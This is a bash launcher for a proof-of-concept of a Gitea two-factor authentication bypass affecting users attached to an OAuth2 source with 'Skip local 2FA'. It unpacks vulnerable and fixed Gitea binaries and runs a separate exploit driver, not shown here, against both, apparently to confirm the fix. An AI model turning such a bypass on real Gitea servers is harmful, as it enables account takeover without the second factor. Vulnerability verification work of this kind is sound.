#!/usr/bin/env bash
# GiteaSesame — real-binary PoC for the Gitea 2FA bypass on password/Basic auth
# for users attached to an OAuth2 source with "Skip local 2FA".
#
# Extracts the two real Gitea binaries built from:
#   vulnerable: go-gitea/gitea v28.5.0 (tag commit e8593fc0200c32cf9a6511de73fe87d93f8fceb2)
#   fixed:      the same tree + upstream fix 04fa0f0383998598ff466812867cba64516678f2
# and the Gitea static assets needed by the dynamic (non-bindata) build.
set -euo pipefail
cd "$(dirname "$0")"

TMPROOT="${TMPDIR:-/tmp}/opencode"
mkdir -p "$TMPROOT"
WORK="$(mktemp -d "$TMPROOT/giteasesame.XXXXXX")"
cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT

echo "[*] extracting real Gitea v28.5.0 (vulnerable) and fixed binaries..."
gzip -dc vendor/gitea-vuln.gz > "$WORK/gitea-vuln"
gzip -dc vendor/gitea-fixed.gz > "$WORK/gitea-fixed"
chmod +x "$WORK/gitea-vuln" "$WORK/gitea-fixed"

echo "[*] extracting Gitea options/templates/public static assets..."
mkdir -p "$WORK/assets"
tar xzf vendor/gitea-assets.tar.gz -C "$WORK/assets"

echo "[*] running exploit driver against both real binaries..."
timeout 100 python3 exploit.py \
  --vuln "$WORK/gitea-vuln" \
  --fixed "$WORK/gitea-fixed" \
  --assets "$WORK/assets" \
  --work "$WORK"
